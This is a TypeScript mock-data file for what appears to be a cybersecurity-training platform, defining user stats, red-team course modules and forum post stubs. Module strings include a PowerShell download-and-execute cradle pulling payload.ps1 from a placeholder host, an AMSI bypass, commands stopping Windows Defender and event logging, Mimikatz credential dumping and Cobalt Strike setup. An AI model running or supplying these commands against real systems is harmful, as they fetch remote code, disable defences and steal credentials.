import { Course, ForumPost, UserStats } from './types';

export const USER_STATS: UserStats = {
  level: 42,
  xp: 18450,
  nextLevelXp: 20000,
  completedModules: 142,
  activeCertifications: 3,
  skillRadar: [
    { subject: 'Web Exploitation', A: 85, fullMark: 100 },
    { subject: 'Privilege Escalation', A: 65, fullMark: 100 },
    { subject: 'Cryptography', A: 40, fullMark: 100 },
    { subject: 'Reverse Engineering', A: 55, fullMark: 100 },
    { subject: 'Network Recon', A: 90, fullMark: 100 },
    { subject: 'Social Engineering', A: 30, fullMark: 100 },
  ],
};

const generateDetailedCourseContent = (title: string, concepts: string[], commands: string[]) => {
  let lines = [];
  lines.push(`# ${title} - In-Depth Analysis`);
  lines.push(`Welcome to the advanced module covering ${title}. This module provides a comprehensive technical breakdown required to master this domain. Read carefully and execute the labs sequentially.`);
  lines.push(``);
  
  for(let i = 0; i < 97; i++) {
    if (i % 15 === 0) {
       lines.push(`## Phase ${Math.floor(i/15) + 1}: ${concepts[Math.floor(i/15) % concepts.length]}`);
       lines.push(`In this phase, we explore the core principles of ${concepts[Math.floor(i/15) % concepts.length]}. Understanding the underlying mechanism is critical before executing any payload or scanner. Proper scoping is legally required.`);
    } else if (i % 8 === 0) {
       lines.push(`> ${commands[(i/8) % commands.length]}`);
       lines.push(`The above command initiates the execution block. Note the operational flags: they are specifically chosen to evade simple heuristic detection while maximizing data extraction and footprinting efficiency.`);
    } else if (i % 5 === 0) {
       lines.push(`- Key OPSEC Insight: Always verify the target scope. Unauthorized execution against out-of-scope assets is a violation of engagement rules and federal law.`);
    } else if (i % 3 === 0) {
       lines.push(`Concept ${i}: When analyzing network traffic or application behavior in the context of ${title}, it is frequently observed that unvalidated inputs or misconfigured ACLs lead directly to the vulnerabilities discussed here.`);
    } else {
       lines.push(`Operational Log [SEQ-${i}]: The operator must map the attack surface comprehensively. Look for anomalies in the response headers, timing discrepancies during the handshake, or stack traces that leak internal framework details (e.g. Django debug screens or Spring Boot actuators).`);
    }
  }
  return lines.join('\n');
};

export const MOCK_COURSES: Course[] = [
  {
    id: 'c_1',
    title: 'Certified Red Team Professional (CRTP)',
    description: 'Master the art of Active Directory exploitation and lateral movement across enterprise networks.',
    level: 'Advanced',
    tags: ['Active Directory', 'Windows', 'Red Teaming'],
    progress: 0,
    modules: [
      { 
        id: 'm_1', 
        title: 'AD Trust Boundaries Theory', 
        type: 'theory', 
        durationMinutes: 45, 
        completed: false, 
        content: generateDetailedCourseContent('AD Trust Boundaries', ['Forest Topologies', 'Kerberos Delegation', 'NTLM Relaying', 'SID History'], ['Get-ADTrust -Filter *', 'Rubeus.exe asreproast', 'Invoke-BloodHound -CollectionMethod All', 'crackmapexec smb <IP> -u user -p pass'])
      },
      { 
        id: 'm_2', 
        title: 'BloodHound & SharpHound Setup', 
        type: 'installation', 
        durationMinutes: 30, 
        completed: false, 
        content: generateDetailedCourseContent('BloodHound Ingestion', ['Graph Theory', 'Neo4j Administration', 'Cypher Queries', 'Evasion'], ['sudo neo4j start', 'Sharphound.exe -c All --zipfilename loot.zip', 'Invoke-Mimikatz -DumpCreds', 'MATCH (u:User) RETURN u LIMIT 10'])
      },
      { 
        id: 'm_3', 
        title: 'Kerberoasting Execution', 
        type: 'practical', 
        durationMinutes: 120, 
        completed: false, 
        content: generateDetailedCourseContent('Kerberoasting', ['Service Principal Names', 'Ticket Granting Tickets', 'RC4 Encryption', 'Hashcat Cracking'], ['GetUserSPNs.py -request -dc-ip <IP>', 'hashcat -m 13100 hash.txt rockyou.txt', 'mimikatz "kerberos::list"', 'klist purge'])
      },
    ],
  },
  {
    id: 'c_2',
    title: 'Web Application Pentesting (WAP)',
    description: 'A comprehensive guide to discovering, exploiting, and mitigating OWASP Top 10 vulnerabilities.',
    level: 'Intermediate',
    tags: ['Web', 'OWASP', 'Burp Suite'],
    progress: 0,
    modules: [
      { 
        id: 'm_4', 
        title: 'HTTP/S Protocol Deep Dive', 
        type: 'theory', 
        durationMinutes: 60, 
        completed: false, 
        content: generateDetailedCourseContent('HTTP/S Protocol', ['TCP Handshake', 'TLS Handshake', 'HTTP Methods', 'Status Codes'], ['curl -I -X OPTIONS <URL>', 'openssl s_client -connect <IP>:443', 'nc -nv <IP> 80', 'nmap --script ssl-enum-ciphers'])
      },
      { 
        id: 'm_5', 
        title: 'Configuring Burp Suite Pro', 
        type: 'installation', 
        durationMinutes: 20, 
        completed: false, 
        content: generateDetailedCourseContent('Burp Suite configuration', ['Proxy Chains', 'CA Certificates', 'Intruder Payloads', 'Repeater Optimization'], ['java -jar burpsuite_pro.jar', 'export http_proxy=http://127.0.0.1:8080', 'cat payload.txt | wfuzz', 'ffuf -w wordlist.txt -u http://<IP>/FUZZ'])
      },
      { 
        id: 'm_6', 
        title: 'Blind SQLi Exploitation', 
        type: 'practical', 
        durationMinutes: 90, 
        completed: false, 
        content: generateDetailedCourseContent('Blind SQLi', ['Time-based Inferencing', 'Boolean-based Inferencing', 'Union Injection', 'Database Enumeration'], ['sqlmap -u "<URL>" --dbs --batch', 'sqlmap -u "<URL>" -D public --tables', 'python3 blind_sqli.py --target <IP>', 'sleep(10)--'])
      },
    ],
  },
  {
    id: 'c_3',
    title: 'Initial Access Brokerage',
    description: 'Learn modern phishing, payload delivery, and evasion techniques to establish the first foothold.',
    level: 'Intermediate',
    tags: ['Phishing', 'Malware', 'Evasion'],
    progress: 0,
    modules: [
      { 
        id: 'm_7', 
        title: 'Weaponizing Office Macros', 
        type: 'theory', 
        durationMinutes: 50, 
        completed: false, 
        content: generateDetailedCourseContent('VBA Obfuscation', ['AutoOpen Execution', 'String Obfuscation', 'API Hooking', 'Process Injection'], ['maldoc.py --input payload.bin --output doc.doc', 'VBA-Stomping -i file.doc', 'certutil -decode b64.txt exe.exe', 'powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString(\'http://<IP>/payload.ps1\')"'])
      },
      { 
        id: 'm_8', 
        title: 'Cobalt Strike Infrastructure', 
        type: 'installation', 
        durationMinutes: 180, 
        completed: false, 
        content: generateDetailedCourseContent('C2 Architecture', ['TeamServer Deployment', 'Malleable C2 Profiles', 'Redirectors', 'Domain Fronting'], ['sudo ./teamserver <IP> <Password>', 'c2lint profile.profile', 'iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080', 'socat TCP4-LISTEN:80,fork TCP4:<C2_IP>:80'])
      },
      { 
        id: 'm_9', 
        title: 'Bypassing AMSI', 
        type: 'practical', 
        durationMinutes: 120, 
        completed: false, 
        content: generateDetailedCourseContent('AMSI Evasion', ['Memory Patching', 'Reflection', 'AmsiScanBuffer Hook', 'ETW Disabling'], ['[Ref].Assembly.GetType("System.Management.Automation.AmsiUtils").GetField("amsiInitFailed","NonPublic,Static").SetValue($null,$true)', 'Invoke-Obfuscation -ScriptBlock {Write-Host "Test"}', 'logman stop EventLog-Application -ets', 'sc stop WinDefend'])
      },
    ],
  },
  {
    id: 'c_4',
    title: 'Advanced Threat Emulation & OSINT Ops',
    description: 'Master operational intelligence, reconnaissance telemetry, and defensive network posture validation.',
    level: 'Advanced',
    tags: ['OSINT', 'Recon', 'Threat Intel'],
    progress: 0,
    modules: [
      { 
        id: 'm_10', 
        title: 'Passive Reconnaissance & OSINT Telemetry Theory', 
        type: 'theory', 
        durationMinutes: 55, 
        completed: false, 
        content: generateDetailedCourseContent('OSINT Reconnaissance Fundamentals', ['BGP Routing Analysis', 'Certificate Transparency Logs', 'DNS Topology Mapping', 'Autonomous System Number (ASN) Correlation'], ['amass enum -passive -d target.corp', 'subfinder -d target.corp -silent', 'whois -h whois.radb.net -- \'-i origin AS13335\'', 'curl -s "https://crt.sh/?q=%25.target.corp&output=json" | jq -r \'.[].name_value\' | sort -u'])
      },
      { 
        id: 'm_11', 
        title: 'DNS Zone Transfer & Subdomain Enumeration Theory', 
        type: 'theory', 
        durationMinutes: 50, 
        completed: false, 
        content: generateDetailedCourseContent('DNS Architecture & Exploitation', ['Zone Transfer Vulnerabilities (AXFR)', 'DNSSEC Validation', 'CNAME Takeover Cascades', 'Wildcard Resolving Risks'], ['dig axfr @ns1.target.corp target.corp', 'dnsrecon -d target.corp -t axfr', 'dnsenum --enum target.corp', 'massdns -r resolvers.txt -t A domains.txt -o S'])
      },
      { 
        id: 'm_12', 
        title: 'Social Engineering Principles & Threat Actor Psychology Theory', 
        type: 'theory', 
        durationMinutes: 45, 
        completed: false, 
        content: generateDetailedCourseContent('Cognitive Exploitation & Social Engineering', ['Pretext Engineering', 'Cognitive Bias Triggers', 'Voice Phishing (Vishing) Protocols', 'Digital Identity Forgery'], ['gophish -c config.json', 'setoolkit --payload cred_harvester', 'sherlock target_username --print-found', 'osintgram target_user'])
      },
    ],
  },
  {
    id: 'c_5',
    title: 'Binary Exploitation & Memory Safety',
    description: 'Explore low-level x86/ARM architecture, stack and heap internals, and memory corruption theory.',
    level: 'Advanced',
    tags: ['BinExp', 'Assembly', 'Reverse Engineering'],
    progress: 0,
    modules: [
      { 
        id: 'm_13', 
        title: 'Stack Buffer Overflows & Return-Oriented Programming (ROP) Theory', 
        type: 'theory', 
        durationMinutes: 75, 
        completed: false, 
        content: generateDetailedCourseContent('Stack Smashing & ROP Chain Mechanics', ['Stack Frame Geometry', 'Return Address Overwriting', 'Gadget Discovery & Alignment', 'NX / DEP Mitigation Bypass'], ['ROPgadget --binary vulnerable_elf --ropchain', 'checksec --file=target_bin', 'gdb-pwndbg ./target_bin', 'ropper --file ./vuln --search "pop rdi; ret"'])
      },
      { 
        id: 'm_14', 
        title: 'Linux Kernel Space Defense & Memory Mitigations Theory', 
        type: 'theory', 
        durationMinutes: 65, 
        completed: false, 
        content: generateDetailedCourseContent('Kernel Space Security Architecture', ['Address Space Layout Randomization (ASLR)', 'Kernel Page Table Isolation (KPTI)', 'Stack Canaries (SSP)', 'Control Flow Integrity (CFI)'], ['cat /proc/sys/kernel/randomize_va_space', 'sysctl -a | grep kptr_restrict', 'readelf -s /lib/x86_64-linux-gnu/libc.so.6 | grep system', 'dmesg | grep -i segfault'])
      },
    ],
  },
  {
    id: 'c_6',
    title: 'Defensive Architecture & Cryptographic Systems',
    description: 'Comprehensive analysis of modern asymmetric cryptography, zero-trust perimeter defense, and protocol security.',
    level: 'Intermediate',
    tags: ['Cryptography', 'Zero-Trust', 'Blue Team'],
    progress: 0,
    modules: [
      { 
        id: 'm_15', 
        title: 'Asymmetric Cryptography & Public Key Infrastructure Theory', 
        type: 'theory', 
        durationMinutes: 60, 
        completed: false, 
        content: generateDetailedCourseContent('Cryptographic Foundations & PKI', ['RSA Mathematical Principles & Factoring', 'Elliptic Curve Cryptography (ECC)', 'Diffie-Hellman Key Exchange', 'Post-Quantum Lattice Cryptography'], ['openssl genpkey -algorithm RSA -out private.pem -pkeyopt rsa_keygen_bits:4096', 'openssl ecparam -name secp384r1 -genkey -noout -out ec_key.pem', 'openssl s_client -connect internal.corp:443 -tls1_3', 'openssl x509 -in cert.crt -text -noout'])
      },
      { 
        id: 'm_16', 
        title: 'Zero-Trust Architecture & Identity Boundary Control Theory', 
        type: 'theory', 
        durationMinutes: 50, 
        completed: false, 
        content: generateDetailedCourseContent('Zero-Trust Architecture Framework', ['Microsegmentation Principles', 'Continuous Authentication & Behavioral Risk Scoring', 'Software-Defined Perimeter (SDP)', 'Least-Privilege Role-Based Access Control'], ['nmap --script nbstat.nse -p 137 <SUBNET>', 'iptables -L -n -v --line-numbers', 'tcpdump -i eth0 -n -s 0 -c 100 port not 22', 'vault status'])
      },
    ],
  },
];

export const MOCK_FORUM_POSTS: ForumPost[] = [
  {
    id: 'p_1',
    author: 'void_pointer',
    title: 'Zero-day drop: New CVE-2026-X router exploit PoC',
    content: 'Sharing my latest findings on the recently disclosed memory corruption vulnerability...',
    tags: ['Exploit', 'Hardware', 'PoC'],
    replies: 124,
    views: 4092,
    timestamp: '2 hours ago',
    isPinned: true,
  },
  {
    id: 'p_2',
    author: 'null_sec',
    title: 'Troubleshooting: Responder not catching NTLMv2 hashes',
    content: 'I have set up Responder on my eth0 interface but I am not seeing any LLMNR/NBT-NS poisoning traffic...',
    tags: ['Help', 'Network', 'Active Directory'],
    replies: 12,
    views: 304,
    timestamp: '5 hours ago',
  },
];
